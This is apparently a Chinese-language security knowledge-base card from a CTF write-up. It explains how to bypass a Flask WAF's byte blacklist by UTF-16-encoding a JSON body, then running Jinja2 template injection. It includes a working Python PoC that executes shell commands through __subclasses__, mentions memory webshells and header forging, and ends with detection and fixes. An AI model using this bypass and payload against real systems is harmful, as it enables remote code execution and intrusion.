---
id: web-python-ssti-flask-json-utf16-body-byte-waf-bypass
title: Flask SSTI 字节级 WAF 绕过：含 {{ }} 的 JSON body 整体编码为 UTF-16，request.data 扫不到而 json.loads 自动识别
type: scenario
domain: web
path: web/python/ssti
technique: flask-json-utf16-body-byte-waf-bypass
tags:
- ssti
- flask
- waf-bypass
- utf-16
- json
- encoding
- parser-differential
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1159
  verified_at: '2026-12-13T13:43:37+08:00'
  notes: 已对照原文源码截图核对；WAF对request.data字节匹配与json.loads按BOM识别UTF-16的差异已本地验证成立
url: /docs/web/python/ssti/web-python-ssti-flask-json-utf16-body-byte-waf-bypass/
draft: false
kb_aliases:
- UTF-16 请求体绕过 WAF
- JSON 编码绕过
- request.data 字节匹配
- json.loads 自动识别 UTF-16
- Flask SSTI WAF 绕过
---

## 一句话结论

当 Flask 的 `before_request` 用 `request.data` 的原始字节做黑名单匹配（本题禁 `\u`、`{{`、`}}`、`{%`、`%}`），而接口又用 `request.get_json()["code"]` 把用户 JSON 交给 `render_template_string` 时，把整个 JSON body 编码成 UTF-16 再发送即可：WAF 按字节找不到了 ASCII 的 `{{`（UTF-16 下是 `7B 00 7B 00`），而 Python `json.loads` 对 bytes 会按 BOM/空字节自动识别 UTF-16 并正确解码，模板注入照常触发。

## 原理

- **WAF 层**：`ban = {b"\\u", b"{{", b"}}", b"{%", b"%}"}`，直接对 `request.data`（原始请求体 bytes）做子串匹配——它假设 body 是 UTF-8/ASCII 文本。连 `\u` 都禁，说明作者知道 `{{` 这类 JSON 转义绕过。
- **解析层**：Flask/Werkzeug 的 `request.get_json()` 把原始 bytes 交给 `json.loads`；Python 标准库对 bytes 输入会按 RFC 4627 的编码探测规则处理——有 BOM 按 BOM，否则看前 4 字节的空字节分布判定 UTF-8/UTF-16-LE/BE/UTF-32。因此 UTF-16LE 编码的 body 能被完整解码。
- **差异点**：同一份 body，WAF 看到 `7B 00 7B 00 ...`（不含 `b"{{"`），json 解码后得到 `{{ ... }}`。两层对“同一个字节串”的解释不同，黑名单因此失效。
- **为什么 payload 还能执行**：解码后的 `code` 字段内容不变（仍是 Jinja2 表达式），`render_template_string` 正常渲染执行；编码只改变传输层字节，不改变语义。
- **前置条件**：`before_request` 还做了 X-Forwarded-For 校验（要求包含 php-apache 的 IP）和数据库 token 校验——这些是业务前提，需先从同网络其他服务（共享数据库）拿到 token 并伪造 XFF；WAF 是最后一层。
- **同类思路**：IBM037/EBCDIC 的 urlencoded body、UTF-32、multipart 分块、双重编码——本质都是“WAF 解码视角与后端解析视角不一致”。

## 触发条件

- Flask 应用把 `request.get_json()` 的字段拼进 `render_template_string`（SSTI）。
- WAF/过滤器在 `before_request` 中对 `request.data` 或原始请求字符串做 ASCII 子串黑名单。
- 后端通过 `request.get_json()`/`json.loads(bytes)` 解析 JSON，未强制 UTF-8 解码。
- 请求体编码与 Content-Type 允许 application/json（UTF-16 编码的 JSON 仍按同一类型发送）。

## 利用步骤

1. 确认注入点：构造普通 JSON `{"code":"{{7*7}}"}`，触发 WAF（如 401/403）说明黑名单生效。
2. 把同样的 JSON 字符串用 `encode("utf-16")` 编码后作为 body 发送，Content-Type 仍为 `application/json`；WAF 按字节匹配不到 `{{`。
3. 观察是否返回模板渲染结果（或命令输出）；若不执行，确认后端是否成功解析 JSON（可先用 `{"code":"7*7"}` 的 UTF-16 版本调试）。
4. 换成完整 SSTI payload（读文件/执行命令/写内存马）；如 `\u` 等词也被禁，注意 payload 内不要再出现这些字面量。
5. 需要时补上业务前置（XFF、token 等），再重放。

## PoC

```python
import requests, json

url = "http://target:23333/"
payload = {"code": "{{().__class__.__mro__[-1].__subclasses__()[226].__init__.__globals__['__builtins__']['__import__']('os').popen('cat /flag').read()}}"}
body = json.dumps(payload).encode("utf-16")     # WAF 看不到 b"{{"，json.loads 能解码

headers = {
    "Host": "flask-app",
    "X-Forwarded-For": "<php-apache 容器 IP>",
    "token": "<数据库中的 token>",
    "Content-Type": "application/json",
}
print(requests.post(url, headers=headers, data=body).text)
```

说明：源码与请求结构来自题目样本，原文以 UTF-16 编码 body 绕过 `\u/{{/}}/{%/%}` 黑名单并拿到 flag；脚本未在本机复跑，子类下标需按目标环境枚举。

## 变体与关联

- **编码变体**：UTF-16LE/BE（带/不带 BOM）、UTF-32、EBCDIC/IBM037 的 urlencoded body、multipart 边界拆分、双重 URL 编码。
- **解析器差异变体**：后端先按 `charset` 解码再 json 解析；或框架有独立编码探测逻辑时，需按实际行为调整。
- **关联卡片**：[[web-generic-sqli-charset-ibm037-urlencoded-body-waf-bypass]]（同一“WAF 解码视角 vs 后端解析视角”原理的 SQLi 版）、[[web-python-framework-json-unicode-dunder-blacklist-bypass-config-xml-xxe]]（JSON `\u` 转义绕过 dunder 黑名单）、[[web-python-ssti-jinja2-waf-bypass-hex-attr-args]]（SSTI 编码/参数拆分类绕过）。
- **边界**：WAF 若对 body 做编码探测（BOM/空字节分析）或先 `json.loads` 再做字符串匹配，本绕过失效；后端若强制 UTF-8 解码则 UTF-16 body 解析失败。

## 检测与防御

- **修复**：WAF 在匹配前先按 JSON 规则解析/解码（或直接对解析后的字段做检查），并拒绝非 UTF-8 编码的请求体。
- **加固**：禁止 `render_template_string` 渲染用户输入；使用 SandboxedEnvironment。
- **检测**：Content-Type 为 JSON 但 body 含大量 `00` 空字节（UTF-16 特征）；同一 IP 先触发黑名单 401 后改用非 UTF-8 body 重试；请求体编码与声明 charset 不一致。
